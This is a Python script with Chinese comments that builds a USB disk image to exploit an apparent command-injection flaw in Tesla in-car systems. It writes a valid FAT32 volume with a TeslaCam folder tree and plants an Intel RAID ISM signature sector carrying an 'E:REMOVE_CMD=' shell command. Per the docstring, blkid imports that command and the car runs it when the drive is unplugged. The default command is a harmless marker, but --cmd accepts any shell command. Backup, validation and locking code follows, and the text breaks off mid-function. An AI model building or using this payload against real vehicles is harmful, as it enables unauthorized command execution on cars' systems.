#!/usr/bin/env python3
"""
构造「REMOVE_CMD 注入」测试 U 盘（稳妥版 / 含 FAT32 + TeslaCam 目录）。

稳妥版 = 裸载荷扇区 + 一块真正可挂载的 FAT32 分区（内含 TeslaCam 目录树）。
这样车机插入后会把盘当「行车记录仪 U 盘」去挂载，mounterd 必然跑 blkid
读 N-2 扇区，从而导入 E:REMOVE_CMD 环境变量，拔盘触发。

盘面:
  LBA 0            : MBR（一个 FAT32 LBA 分区，0x55AA）
  LBA 2048 ..      : FAT32 分区（BPB + FSInfo + 备份BPB + 2×FAT + 根目录 + TeslaCam 树）
  ... 未分配 ...
  LBA N-2          : ★ 载荷扇区（Intel ISM 签名 + E:REMOVE_CMD=...）
  LBA N-1          : 空白

载荷原理见 README（Tesla-CMD / CVE 报告）。本工具只做「盘」。

用法:
  python3 build_remove_cmd_usb.py --image teslacam.img --size-mb 64
  python3 build_remove_cmd_usb.py --image x.img --cmd '/bin/sh -c "id >/run/usb-cmd-marker"'
  python3 build_remove_cmd_usb.py --hex            # 只看载荷扇区

注意：本文件旧的 --device 整盘镜像写入入口已停用（无 v2 备份/空闲检查/明确确认）。
真实写盘请使用 make_usb.py --device /dev/rdiskN --yes [--force-dedicated]。
真实设备只接受整盘设备名（/dev/rdiskN 或 /dev/diskN），分区名一律拒绝。
"""

import argparse, fcntl, glob, hashlib, json, os, struct, sys, tempfile, time

SIG = b"Intel Raid ISM Cfg Sig. "
assert len(SIG) == 24
DEFAULT_CMD = b'/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"'

BPS = 512                 # bytes per sector
RESERVED = 32             # reserved sectors before FAT (BPB..FSInfo..backup)
NFATS = 2
SPC = 1                   # sectors per cluster (cluster = 1 sector = 512B)
PART_START = 2048
TAIL = 2048               # unallocated sectors at disk end


# ─────────────────────────── 载荷扇区 ───────────────────────────
def build_payload_sector(cmd: bytes) -> bytes:
    payload = SIG + b"\n" + b"E:REMOVE_CMD=" + cmd + b"\n"
    if len(payload) > BPS:
        raise ValueError(f"命令过长: {len(payload)} > {BPS}")
    return payload.ljust(BPS, b"\x00")


# ─────────────────────────── MBR ───────────────────────────
def build_mbr(part_start: int, part_size: int) -> bytes:
    mbr = bytearray(BPS)
    e = 446
    mbr[e:e+4] = b"\x00\xfe\xff\xff"           # status + CHS start(占位)
    mbr[e+4] = 0x0C                             # 类型 FAT32 LBA
    mbr[e+5:e+8] = b"\xfe\xff\xff"             # CHS end(占位)
    mbr[e+8:e+12] = struct.pack("<I", part_start)
    mbr[e+12:e+16] = struct.pack("<I", part_size)
    mbr[510:512] = b"\x55\xaa"
    return bytes(mbr)


# ─────────────────────────── FAT32 几何 ───────────────────────────
def fat32_geometry(part_size: int):
    """按分区大小自动选簇大小(1/2/4/8…)，保证 clusters>=65525 且 FAT32 合法。"""
    spc = 1
    while spc <= 64:
        fat_sz = 1
        while True:
            data_sectors = part_size - RESERVED - NFATS * fat_sz
            if data_sectors <= 0:
                break
            clusters = data_sectors // spc
            need = (clusters + 2) * 4
            need = (need + BPS - 1) // BPS
            if need == fat_sz:
                break
            fat_sz = need
        data_start = RESERVED + NFATS * fat_sz
        clusters = (part_size - data_start) // spc
        if clusters >= 65525:
            return fat_sz, data_start, clusters, spc
        spc *= 2
    raise ValueError(f"分区太小做不了 FAT32（part={part_size} 扇区），把 --size-mb 调大")


# ─────────────────────────── FAT32 结构 ───────────────────────────
def build_boot_sector(part_start: int, part_size: int, fat_sz: int, label: bytes, spc: int = 1) -> bytes:
    bs = bytearray(BPS)
    bs[0:3] = b"\xEB\x58\x90"
    bs[3:11] = b"MSWIN4.1"
    struct.pack_into("<H", bs, 0x0B, BPS)
    bs[0x0D] = spc
    struct.pack_into("<H", bs, 0x0E, RESERVED)
    bs[0x10] = NFATS
    struct.pack_into("<H", bs, 0x11, 0)             # root entries (0 for FAT32)
    struct.pack_into("<H", bs, 0x13, 0)             # total sectors 16
    bs[0x15] = 0xF8                                  # media
    struct.pack_into("<H", bs, 0x16, 0)             # FAT size 16
    struct.pack_into("<H", bs, 0x18, 63)            # spt
    struct.pack_into("<H", bs, 0x1A, 255)           # heads
    struct.pack_into("<I", bs, 0x1C, part_start)    # hidden sectors
    struct.pack_into("<I", bs, 0x20, part_size)     # total sectors 32
    struct.pack_into("<I", bs, 0x24, fat_sz)        # FAT size 32
    struct.pack_into("<H", bs, 0x28, 0)             # ext flags
    struct.pack_into("<H", bs, 0x2A, 0)             # fs version
    struct.pack_into("<I", bs, 0x2C, 2)             # root cluster
    struct.pack_into("<H", bs, 0x30, 1)             # FSInfo sector
    struct.pack_into("<H", bs, 0x32, 6)             # backup boot sector
    bs[0x40] = 0x80                                  # drive number
    bs[0x42] = 0x29                                  # boot signature
    struct.pack_into("<I", bs, 0x43, 0x7E5A2026)     # volume id
    bs[0x47:0x52] = label[:11].ljust(11, b" ")       # volume label
    bs[0x52:0x5A] = b"FAT32   "
    bs[510:512] = b"\x55\xaa"
    return bytes(bs)


def build_fsinfo(free_count: int = 0xFFFFFFFF, next_free: int = 0xFFFFFFFF) -> bytes:
    s = bytearray(BPS)
    struct.pack_into("<I", s, 0, 0x41615252)
    struct.pack_into("<I", s, 484, 0x61417272)
    struct.pack_into("<I", s, 488, free_count)
    struct.pack_into("<I", s, 492, next_free)
    struct.pack_into("<H", s, 510, 0xAA55)
    return bytes(s)


def dirent(name11: bytes, attr: int, cluster: int, size: int = 0) -> bytes:
    e = bytearray(32)
    e[0:11] = name11
    e[11] = attr
    # 时间/日期：2026-01-01 00:00:00
    date = ((2026 - 1980) << 9) | (1 << 5) | 1
    struct.pack_into("<H", e, 14, 0)        # crt time
    struct.pack_into("<H", e, 16, date)     # crt date
    struct.pack_into("<H", e, 18, date)     # last access date
    struct.pack_into("<H", e, 20, 0)        # cluster hi
    struct.pack_into("<H", e, 22, 0)        # wrt time
    struct.pack_into("<H", e, 24, date)     # wrt date
    struct.pack_into("<H", e, 26, cluster & 0xFFFF)  # cluster lo
    struct.pack_into("<I", e, 28, size)
    return bytes(e)


def name83(name: str) -> bytes:
    name = name.upper()
    base, _, ext = name.partition(".")
    return (base[:8].ljust(8) + ext[:3].ljust(3)).encode("ascii")


def _short_83(longname: str) -> bytes:
    """为长名生成唯一 8.3 短名：<=8 且无扩展则直接用；否则 6 字符 + ~1。"""
    up = longname.upper()
    base, _, ext = up.partition(".")
    base = "".join(c for c in base if c not in ' "*/:<>?\\|+,;=[]')
    ext = "".join(c for c in ext if c not in ' "*/:<>?\\|+,;=[]')[:3]
    if len(base) <= 8 and len(longname) <= 8:
        return (base.ljust(8) + ext.ljust(3)).encode("ascii")
    base = base[:6]
    return (base.ljust(6) + "~1" + ext.ljust(3)).encode("ascii")


def _lfn_checksum(short11: bytes) -> int:
    s = 0
    for c in short11:
        s = (((s & 1) << 7) + (s >> 1) + c) & 0xFF
    return s


def _lfn_entries(longname: str, short11: bytes) -> bytes:
    """生成 LFN 长文件名项（按磁盘顺序=逆序），后面接短名项。"""
    cs = _lfn_checksum(short11)
    cus = [ord(ch) for ch in longname]
    cus.append(0x0000)                          # 终止符
    while len(cus) % 13 != 0:
        cus.append(0xFFFF)
    n = len(cus) // 13
    # LFN 13 个 UTF-16 字符在项内的三段落位（不连续！）
    offs = [1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30]
    raw = []
    for i in range(n):
        seq = i + 1
        e = bytearray(32)
        e[0] = seq | (0x40 if seq == n else 0x00)   # 序号，末项置 0x40
        e[11] = 0x0F                                 # LFN 属性
        e[12] = 0x00                                 # type
        e[13] = cs                                   # 短名校验和
        e[26] = 0x00                                 # first cluster = 0
        e[27] = 0x00
        for j in range(13):
            struct.pack_into("<H", e, offs[j], cus[i * 13 + j])
        raw.append(bytes(e))
    raw.reverse()                                # 逆序写盘
    return b"".join(raw)


def dir_entry(longname: str, cluster: int) -> bytes:
    """长名目录项 = LFN 项 + 8.3 项（attr=目录）。"""
    short11 = _short_83(longname)
    return _lfn_entries(longname, short11) + dirent(short11, 0x10, cluster)


def build_partition(part_start: int, part_size: int, label: bytes) -> bytes:
    fat_sz, data_start, clusters, spc = fat32_geometry(part_size)
    part = bytearray(part_size * BPS)

    def wrt(lba_in_part, data):
        off = lba_in_part * BPS
        part[off:off + len(data)] = data

    bs = build_boot_sector(part_start, part_size, fat_sz, label, spc)
    wrt(0, bs)
    free = clusters - 5
    wrt(1, build_fsinfo(free, 7))
    wrt(6, bs)                      # 备份引导
    wrt(7, build_fsinfo(free, 7))   # 备份 FSInfo

    # ── FAT ──
    fat = bytearray(fat_sz * BPS)
    struct.pack_into("<I", fat, 0, 0x0FFFFFF8)
    struct.pack_into("<I", fat, 4, 0x0FFFFFFF)
    # 预留簇: 2=根, 3=TESLACAM, 4=RECENTCLIPS, 5=SAVEDCLIPS, 6=SENTRYCLIPS
    for c in (2, 3, 4, 5, 6):
        struct.pack_into("<I", fat, c * 4, 0x0FFFFFFF)
    wrt(RESERVED, bytes(fat))                 # FAT#1
    wrt(RESERVED + fat_sz, bytes(fat))        # FAT#2

    def cluster_lba(c):
        return data_start + (c - 2) * spc

    def write_dir(c, entries: bytes):
        buf = entries.ljust(spc * BPS, b"\x00")
        wrt(cluster_lba(c), buf)

    # 根目录：TeslaCam（带 LFN 精确大小写）
    root = dir_entry("TeslaCam", 3)
    write_dir(2, root)

    # TeslaCam：必须含 . 和 ..，再放三个子目录
    tc = (dirent(b".          ", 0x10, 3)          # . -> 自身 cluster 3
          + dirent(b"..         ", 0x10, 0)        # .. -> 根(按规范写 0)
          + dir_entry("RecentClips", 4)
          + dir_entry("SavedClips", 5)
          + dir_entry("SentryClips", 6))
    write_dir(3, tc)

    # 各子目录：. 和 ..
    for c in (4, 5, 6):
        d = dirent(b".          ", 0x10, c) + dirent(b"..         ", 0x10, 3)
        write_dir(c, d)

    return bytes(part)


# ─────────────────────────── 整盘镜像 ───────────────────────────
def make_image(path: str, size_mb: int, sec: bytes, label: bytes):
    total = size_mb * 1024 * 1024 // BPS
    part_size = total - PART_START - TAIL
    if part_size <= 0:
        raise ValueError("镜像太小")
    part = build_partition(PART_START, part_size, label)
    with open(path, "wb") as f:
        f.write(build_mbr(PART_START, part_size))
        f.seek(PART_START * BPS)
        f.write(part)
        f.truncate(total * BPS)
        f.seek((total - 2) * BPS)
        f.write(sec)
    print(f"[+] 镜像: {path}  ({size_mb} MB)")
    print(f"    总扇区 N={total}  N-2={total-2}  载荷偏移=0x{(total-2)*BPS:X}")
    print(f"    FAT32 分区: 起始LBA {PART_START}, 扇区数 {part_size}")
    print(f"    分区内: TeslaCam/{{RecentClips,SavedClips,SentryClips}}")


def write_device(dev: str, img: str, yes: bool):
    img_sz = os.path.getsize(img)
    if not yes:
        sys.exit(f"将把 {img} 整盘写入 {dev}（会清空该盘！）。确认加 --yes")
    with open(dev, "r+b") as d:
        d.seek(0, os.SEEK_END)
        dev_sz = d.tell()
        if dev_sz < img_sz:
            sys.exit(f"设备 {dev_sz} 字节 < 镜像 {img_sz}，空间不足")
        d.seek(0)
        with open(img, "rb") as f:
            while True:
                chunk = f.read(4 * 1024 * 1024)
                if not chunk:
                    break
                d.write(chunk)
        d.flush(); os.fsync(d.fileno())
    print(f"[+] 已整盘写入 {dev}（{img_sz} 字节）")


def dump_hex(sec: bytes):
    for i in range(0, BPS, 16):
        row = sec[i:i+16]
        asc = ''.join(chr(b) if 32 <= b < 127 else '.' for b in row)
        print("%04X  %-47s  %s" % (i, ' '.join('%02x' % b for b in row), asc))


def main():
    ap = argparse.ArgumentParser(description="构造 REMOVE_CMD 注入测试 U 盘(稳妥版: FAT32+TeslaCam)")
    ap.add_argument("--hex", action="store_true")
    ap.add_argument("--image", metavar="IMG")
    ap.add_argument("--size-mb", type=int, default=64)
    ap.add_argument("--device", metavar="DEV")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--cmd", default=None)
    ap.add_argument("--label", default="TESLACAM")
    a = ap.parse_args()

    cmd = a.cmd.encode() if a.cmd else DEFAULT_CMD
    sec = build_payload_sector(cmd)
    label = a.label.encode()

    if a.hex:
        print("== 载荷扇区(512B) =="); dump_hex(sec)
        print("\n== E:REMOVE_CMD 值 ==\n  " + cmd.decode(errors="replace"))
        return
    if a.image:
        make_image(a.image, a.size_mb, sec, label)
        return
    if a.device:
        sys.exit('旧的 --device 整盘镜像写入入口已停用：无 v2 备份、目标空闲检查与明确确认；'
                 '请改用 make_usb.py --device /dev/rdiskN --yes [--force-dedicated]')
    ap.print_help()


if __name__ == "__main__":
    main()


# ─────────────────── 真实设备：只写末 512B（不保证保留原文件）───────────────────
import subprocess as _sp
import plistlib as _plist
import re as _re


def _base_disk(dev: str) -> str:
    """整串严格匹配整盘设备名；分区（disk12s3）或任何尾随字符在查询/卸载前拒绝。"""
    if not isinstance(dev, str):
        raise ValueError('设备名必须是字符串')
    m = _re.fullmatch(r'(?:/dev/)?(r?disk\d+)', dev)
    if not m:
        raise ValueError('只支持整盘设备名（/dev/rdiskN 或 /dev/diskN），拒绝分区/非法设备名: %r' % dev)
    return m.group(1)


def media_identity(info: dict) -> str:
    """稳定介质标识（hex sha256）。优先 DiskUUID/VolumeUUID/MediaUUID，
    没有 UUID 时回落到型号+容量+块长（id_source=attributes，身份不足，拒绝自动恢复）。
    缺少型号/UUID/容量返回空串（身份不明）。
    与 Swift DiskWriter.mediaIdentity、C# UsbDisk.MediaIdentity 各自按平台规则一致。"""
    uuid = str(info.get('uuid') or '').strip()
    name = str(info.get('media_name') or '').strip()
    total = int(info.get('total_bytes') or 0)
    bps = int(info.get('bps') or 0)
    if total <= 0 or bps <= 0 or (not uuid and not name):
        return ''
    canon = 'mac|uuid=%s|name=%s|total=%d|bps=%d' % (uuid, name, total, bps)
    return hashlib.sha256(canon.encode('utf-8')).hexdigest()


def identity_strength(info: dict) -> str:
    """uuid = 唯一标识充分；attributes = 仅型号+容量+块长，身份不足；空串 = 身份不明。"""
    if str(info.get('uuid') or '').strip():
        return 'uuid'
    if str(info.get('media_name') or '').strip():
        return 'attributes'
    return ''


def disk_info(dev: str) -> dict:
    """读磁盘真实物理容量(优先 TotalSize)、块长、型号与稳定介质标识。"""
    base = _base_disk(dev)
    diskname = base.replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    pl = _plist.loads(out.stdout)
    total = int(pl.get('TotalSize') or pl.get('Size') or 0)
    bps = int(pl.get('DeviceBlockSize') or 512)
    media_name = str(pl.get('MediaName') or pl.get('IORegistryEntryName') or '').strip()
    model = media_name or diskname
    uuid = ''
    for k in ('DiskUUID', 'VolumeUUID', 'MediaUUID'):
        v = pl.get(k)
        if v is not None:
            t = str(v).strip()
            if t:
                uuid = t
                break
    info = dict(
        node='/dev/' + base,
        raw='/dev/' + diskname.replace('disk', 'rdisk', 1),
        model=str(model).strip(), total_bytes=total, bps=bps,
        sectors=total // 512,
        media_name=media_name, uuid=uuid,
        id_source=identity_strength(dict(uuid=uuid, media_name=media_name)),
        internal=bool(pl.get('Internal')),
        os_internal=bool(pl.get('OSInternalMedia')),
        whole_disk=bool(pl.get('WholeDisk', True)),
        content=str(pl.get('Content') or ''),
        removable=bool(pl.get('RemovableMedia') or pl.get('Removable')),
        readonly_media=bool(pl.get('ReadOnlyMedia')),
        writable_media=pl.get('WritableMedia') if isinstance(pl.get('WritableMedia'), bool) else None,
    )
    info['media_id'] = media_identity(info)
    return info


def eligible_reason(info: dict) -> str:
    """返回不可用原因；空串表示该盘可用于本工具（外接整盘、块长/容量/身份/可写性有效）。"""
    if info.get('internal') or info.get('os_internal'):
        return '内置/系统盘，已排除'
    if not info.get('whole_disk', True):
        return '不是整盘设备，已排除'
    bps = int(info.get('bps') or 0)
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        return '块长 %d 字节不受支持（光学/特殊介质），已排除' % bps
    if int(info.get('total_bytes') or 0) < 4 * 512:
        return '容量过小，已排除'
    if not (info.get('media_id') or media_identity(info)):
        return '无法确定介质标识，已排除'
    if info.get('readonly_media') is True or info.get('writable_media') is False:
        return '只读介质，已排除'
    if info.get('writable_media') is not True:
        return '无法确认可写（diskutil 未返回 WritableMedia=True），已排除'
    return ''


def validate_target(dev: str, info: dict = None) -> dict:
    """写入与恢复共用的目标复核：拒绝内置/系统盘、分区设备、只读/未知目标、异常介质。"""
    info = info or disk_info(dev)
    if info.get('internal') or info.get('os_internal'):
        raise IOError('拒绝操作内置/系统盘：%s。请选择外接 U 盘。' % info.get('node'))
    if not info.get('whole_disk', True):
        raise IOError('拒绝操作分区设备：%s。请选择整盘设备（/dev/rdiskN 或 /dev/diskN）。' % info.get('node'))
    bps = int(info.get('bps') or 0)
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        raise IOError('不支持的介质块长（%d 字节），已拒绝操作：%s' % (bps, info.get('node')))
    if int(info.get('total_bytes') or 0) < 4 * 512:
        raise IOError('磁盘容量过小，无法定位末尾扇区：%s' % info.get('node'))
    if not (info.get('media_id') or media_identity(info)):
        raise IOError('无法确定介质标识（缺少型号/UUID/容量），已拒绝操作：%s' % info.get('node'))
    if info.get('readonly_media') is True or info.get('writable_media') is False:
        raise PermissionError('该盘被系统标记为只读（WritableMedia=%s, ReadOnlyMedia=%s）。'
                              '常见于 SD 卡物理写保护开关打开、或读卡器锁死，换一个 U 盘即可'
                              % (info.get('writable_media'), info.get('readonly_media')))
    if info.get('writable_media') is not True:
        raise IOError('无法确认该盘可写（diskutil 未返回 WritableMedia=True），已拒绝操作：%s'
                      % info.get('node'))
    return info


class IdentityMismatch(IOError):
    """确认后设备身份或几何发生变化（换盘/编号复用/容量变化）。"""


def _geometry(info: dict):
    bps = int(info['bps'] or 512)
    sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
    return bps, sector_off, in_sector, lba


def _check_expect(dev: str, info: dict, expect: dict = None):
    if not expect:
        return
    bps, sector_off, in_sector, lba = _geometry(info)
    cur_id = info.get('media_id') or media_identity(info)
    diffs = []
    if 'media_id' in expect and expect['media_id'] != cur_id:
        diffs.append('介质标识')
    if 'total_bytes' in expect and int(expect['total_bytes']) != int(info['total_bytes']):
        diffs.append('容量')
    if 'bps' in expect and int(expect['bps']) != bps:
        diffs.append('块长')
    if 'lba' in expect and int(expect['lba']) != lba:
        diffs.append('目标 LBA')
    if 'in_sector' in expect and int(expect['in_sector']) != in_sector:
        diffs.append('块内偏移')
    if diffs:
        raise IdentityMismatch('设备身份/几何与确认时不一致（%s 已变化：%s），已取消操作（未修改原盘）。'
                               % ('、'.join(diffs), dev))


def backup_root() -> str:
    d = os.path.expanduser('~/Library/Application Support/TeslaRootSSH/backups')
    os.makedirs(d, exist_ok=True)
    return d


def _payload_offset(total_bytes: int, bps: int):
    """载荷落点：沿用「总扇区(512) - 2」语义，再对齐到设备真实扇区边界。
    返回 (扇区偏移字节, 扇区内偏移, LBA)。"""
    off = (total_bytes // 512 - 2) * 512
    sector_off = off // bps * bps
    return sector_off, off - sector_off, sector_off // bps


# ─────────────────── 备份格式 v2 / 介质标识 / 分区空闲判定 ───────────────────
BACKUP_MAGIC = b"TRSBAK2\n"
BACKUP_FORMAT = "trs-bak-2"
_HEX64 = set('0123456789abcdef')


def _is_int(v) -> bool:
    return isinstance(v, int) and not isinstance(v, bool)


def _is_hex64(v) -> bool:
    return isinstance(v, str) and len(v) == 64 and all(c in _HEX64 for c in v.lower())


def _sha256_hex(data: bytes) -> str:
    return hashlib.sha256(bytes(data)).hexdigest()


def classify_sector_kind(sector_payload: bytes) -> str:
    """当前载荷区已含触发签名/命令 → 本次备份是写入后的快照；否则是原始备份。"""
    if sector_payload.startswith(SIG) or b'E:REMOVE_CMD=' in sector_payload:
        return 'snapshot'
    return 'original'


def _validate_header_types(header) -> dict:
    """严格校验备份头字段类型与取值，返回 header；任何异常抛 ValueError。"""
    if not isinstance(header, dict):
        raise ValueError('备份文件头格式错误')
    str_fields = ('format', 'kind', 'media_id', 'media_name', 'id_source',
                  'created', 'sha256', 'device', 'layout_sha256',
                  'post_sha256', 'payload_sha256')
    for k in str_fields:
        if k not in header or not isinstance(header[k], str):
            raise ValueError('备份文件头字段 %s 缺失或类型错误' % k)
    int_fields = ('total_bytes', 'bps', 'lba', 'in_sector', 'sector_offset', 'data_len')
    for k in int_fields:
        if k not in header or not _is_int(header[k]):
            raise ValueError('备份文件头字段 %s 缺失或类型错误' % k)
    if header['format'] != BACKUP_FORMAT:
        raise ValueError('不支持的备份格式：%r' % (header['format'],))
    if header['kind'] not in ('original', 'snapshot'):
        raise ValueError('备份类型无法识别：%r' % (header['kind'],))
    if header['id_source'] not in ('uuid', 'serial', 'attributes', ''):
        raise ValueError('备份介质标识来源无法识别：%r' % (header['id_source'],))
    if not _is_hex64(header['media_id']):
        raise ValueError('备份介质标识格式错误')
    for k in ('sha256', 'layout_sha256', 'post_sha256', 'payload_sha256'):
        if not _is_hex64(header[k]):
            raise ValueError('备份校验值字段 %s 格式错误' % k)
    if header['total_bytes'] <= 0:
        raise ValueError('备份容量字段无效')
    bps = header['bps']
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        raise ValueError('备份块长字段无效：%d' % bps)
    if header['lba'] < 0 or header['sector_offset'] < 0:
        raise ValueError('备份位置字段无效')
    if header['in_sector'] < 0 or header['in_sector'] + 512 > bps:
        raise ValueError('备份块内偏移字段无效')
    if header['data_len'] < 512 or header['data_len'] != bps:
        raise ValueError('备份数据长度与块长不符')
    return header


def build_backup_bytes(kind, data, info, lba, in_sector, sector_offset, device,
                       layout_sha256, post_sha256, payload_sha256):
    if kind not in ('original', 'snapshot'):
        raise ValueError('未知的备份类型：%r' % (kind,))
    media_id = info.get('media_id') or media_identity(info)
    if not media_id:
        raise ValueError('无法确定介质标识（缺少型号/UUID/容量），已中止')
    data = bytes(data)
    header = {
        'format': BACKUP_FORMAT,
        'kind': kind,
        'media_id': media_id,
        'media_name': str(info.get('media_name') or info.get('model') or ''),
        'id_source': str(info.get('id_source') or identity_strength(info)),
        'total_bytes': int(info['total_bytes']),
        'bps': int(info['bps']),
        'lba': int(lba),
        'in_sector': int(in_sector),
        'sector_offset': int(sector_offset),
        'created': time.strftime('%Y-%m-%dT%H:%M:%S'),
        'sha256': _sha256_hex(data),
        'data_len': len(data),
        'device': str(device),
        'layout_sha256': str(layout_sha256),
        'post_sha256': str(post_sha256),
        'payload_sha256': str(payload_sha256),
    }
    _validate_header_types(header)
    return (BACKUP_MAGIC
            + json.dumps(header, ensure_ascii=False, sort_keys=True).encode('utf-8')
            + b'\n' + data)


def parse_backup(raw: bytes):
    """严格解析备份文件；只接受已识别格式的精确长度，拒绝残缺/损坏/空文件/坏字段。"""
    if not isinstance(raw, (bytes, bytearray)):
        raise ValueError('备份内容类型错误')
    raw = bytes(raw)
    if not raw.startswith(BACKUP_MAGIC):
        raise ValueError('未识别的备份格式（缺少 TRSBAK2 头，可能是旧版或残缺文件）')
    rest = raw[len(BACKUP_MAGIC):]
    nl = rest.find(b'\n')
    if nl <= 0:
        raise ValueError('备份文件头残缺')
    try:
        header = json.loads(rest[:nl].decode('utf-8'))
    except Exception as e:
        raise ValueError('备份文件头无法解析：%s' % e)
    _validate_header_types(header)
    data = rest[nl + 1:]
    if header['data_len'] != len(data):
        raise ValueError('备份数据长度不符（文件 %d 字节，头记录 %d）'
                         % (len(data), header['data_len']))
    if not data:
        raise ValueError('备份数据为空')
    if header['sha256'] != _sha256_hex(data):
        raise ValueError('备份校验值不符（文件损坏）')
    return header, data


def _validate_backup_record(header, data):
    """复验 header/data 的类型、摘要、长度与 kind/内容一致性（直接恢复接口也必须通过）。"""
    _validate_header_types(header)
    if not isinstance(data, (bytes, bytearray)):
        raise ValueError('备份数据格式错误')
    data = bytes(data)
    if len(data) != header['data_len'] or len(data) != header['bps']:
        raise ValueError('备份数据长度 %d 与头记录/块长 %d 不符' % (len(data), header['bps']))
    if _sha256_hex(data) != header['sha256']:
        raise ValueError('备份校验值不符（数据与头不一致）')
    region = data[header['in_sector']:header['in_sector'] + 512]
    kind = classify_sector_kind(region)
    if kind != header['kind']:
        raise ValueError('备份类型与内容不一致（头为 %s，内容判定为 %s）' % (header['kind'], kind))
    return data


def validate_backup_for_disk(header, data, info, lba, in_sector, sector_offset,
                             require_strong=True, require_original=True):
    cur_id = info.get('media_id') or media_identity(info)
    if not cur_id:
        raise ValueError('无法确定当前盘的介质标识，拒绝恢复')
    data = _validate_backup_record(header, data)
    cur_source = info.get('id_source') or identity_strength(info)
    if require_strong:
        if cur_source != 'uuid':
            raise ValueError('当前盘介质标识不足（缺少 UUID，仅型号+容量+块长相同），'
                             '无法唯一确认属于当前盘，拒绝自动恢复')
        if header.get('id_source') != 'uuid':
            raise ValueError('备份介质标识不足（缺少 UUID），拒绝自动恢复')
    else:
        if header.get('id_source') != cur_source:
            raise ValueError('备份介质标识来源与当前盘不一致，拒绝恢复')
    if not header.get('media_id'):
        raise ValueError('备份缺少介质标识，无法确认属于当前盘，拒绝恢复')
    if header['media_id'] != cur_id:
        raise ValueError('备份不属于当前盘（介质标识不匹配），拒绝恢复')
    if header['total_bytes'] != int(info['total_bytes']):
        raise ValueError('备份容量与当前盘不符（备份 %d，当前 %d 字节），拒绝恢复'
                         % (header['total_bytes'], int(info['total_bytes'])))
    if header['bps'] != int(info['bps']):
        raise ValueError('备份块长与当前盘不符（备份 %d，当前 %d 字节），拒绝恢复'
                         % (header['bps'], int(info['bps'])))
    if len(data) != int(info['bps']):
        raise ValueError('备份数据长度 %d 与当前块长 %d 不符，拒绝恢复'
                         % (len(data), int(info['bps'])))
    if (header['lba'] != lba or header['in_sector'] != in_sector
            or header['sector_offset'] != sector_offset):
        raise ValueError('备份位置与当前盘几何不符（备份 LBA %d，当前 LBA %d），拒绝恢复'
                         % (header['lba'], lba))
    if require_original and header['kind'] != 'original':
        raise ValueError('该备份是写入后的快照（snapshot），不是原始扇区备份，拒绝恢复')
    return True


class _DiskLock:
    """同盘互斥（跨进程）：backup_root 下按介质标识加 flock，非阻塞失败即拒绝。"""
    def __init__(self, info: dict):
        key = info.get('media_id') or hashlib.sha1(
            str(info.get('node') or '').encode()).hexdigest()
        self.path = os.path.join(backup_root(), '.lock_%s.lock' % key)
        self.fd = -1

    def __enter__(self):
        self.fd = os.open(self.path, os.O_CREAT | os.O_RDWR, 0o600)
        try:
            fcntl.flock(self.fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        except OSError:
            try:
                os.close(self.fd)
            finally:
                self.fd = -1
            raise IOError('该盘正在被另一个写盘/备份/恢复操作占用，请稍后重试')
        return self

    def __exit__(self, exc_type, exc, tb):
        if self.fd >= 0:
            try:
                fcntl.flock(self.fd, fcntl.LOCK_UN)
            finally:
                os.close(self.fd)
                self.fd = -1


def save_backup(kind, data, info, lba, in_sector, sector_offset, device,
                layout_sha256, post_sha256, payload_sha256):
    """把备份持久化并回读校验（完整字节）；失败抛 IOError（调用方必须中止，不得修改原盘）。
    独占临时文件、发布禁止覆盖、只清理本次创建的文件。"""
    raw = build_backup_bytes(kind, data, info, lba, in_sector, sector_offset, device,
                             layout_sha256, post_sha256, payload_sha256)
    root = backup_root()
    tag = os.path.basename(info['node'])
    base = '%s_LBA%d_%s' % (tag, lba, time.strftime('%Y%m%d_%H%M%S'))
    tmp = None
    final_path = None
    created_final = False
    try:
        fd, tmp = tempfile.mkstemp(dir=root, prefix=base + '.', suffix='.tmp')
        with os.fdopen(fd, 'wb') as f:
            f.write(raw)
            f.flush()
            os.fsync(f.fileno())
        # 完整回读（含完整头）并解析校验
        with open(tmp, 'rb') as f:
            back = f.read()
        if back != raw:
            raise IOError('备份文件回读内容不一致')
        header, bdata = parse_backup(back)
        if bdata != bytes(data) or header.get('kind') != kind:
            raise IOError('备份文件回读校验不一致')
        # 发布禁止覆盖：硬链接失败（已存在）就换下一个名字
        n = 0
        while True:
            name = base + ('' if n == 0 else '_%d' % n) + '.bak'
            candidate = os.path.join(root, name)
            try:
                os.link(tmp, candidate)
                final_path = candidate
                created_final = True
                break
            except FileExistsError:
                n += 1
                if n > 10000:
                    raise IOError('无法生成不重名的备份文件名')
        os.unlink(tmp)
        tmp = None
        with open(final_path, 'rb') as f:
            back2 = f.read()
        if back2 != raw:
            raise IOError('备份文件落盘后校验不一致')
        return os.path.basename(final_path), final_path, header
    except Exception as e:
        if tmp and os.path.exists(tmp):
            try:
                os.remove(tmp)
            except Exception:
                pass
        if created_final and final_path and os.path.exists(final_path):
            try:
                os.remove(final_path)
            except Exception:
                pass
        raise IOError('备份原扇区失败，已中止写入（未修改原盘）：%s' % e)


def find_backup_for_disk(dev, info=None):
    """按介质标识/容量/块长/位置匹配当前盘的原始备份，返回 (path, header, data)。
    只接受新格式、强身份（UUID）且 kind=original；旧版/残缺/快照/身份不足/不符逐文件隔离并说明原因。"""
    info = info or disk_info(dev)
    bps = int(info['bps'] or 512)
    sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
    root = backup_root()
    files = sorted(glob.glob(os.path.join(root, '*.bak'))) if os.path.isdir(root) else []
    if not files:
        raise ValueError('没有找到该盘的原始扇区备份')
    cur_id = info.get('media_id') or media_identity(info)
    if not cur_id:
        raise ValueError('无法确定当前盘的介质标识，拒绝恢复')
    if (info.get('id_source') or identity_strength(info)) != 'uuid':
        raise ValueError('当前盘介质标识不足（缺少 UUID，仅型号+容量+块长相同），'
                         '无法唯一确认属于当前盘，拒绝自动恢复')
    saw_legacy = saw_snapshot = saw_mismatch = saw_corrupt = saw_weak = False
    candidates = []
    for path in files:
        try:
            with open(path, 'rb') as f:
                raw = f.read()
        except Exception:
            saw_corrupt = True
            continue
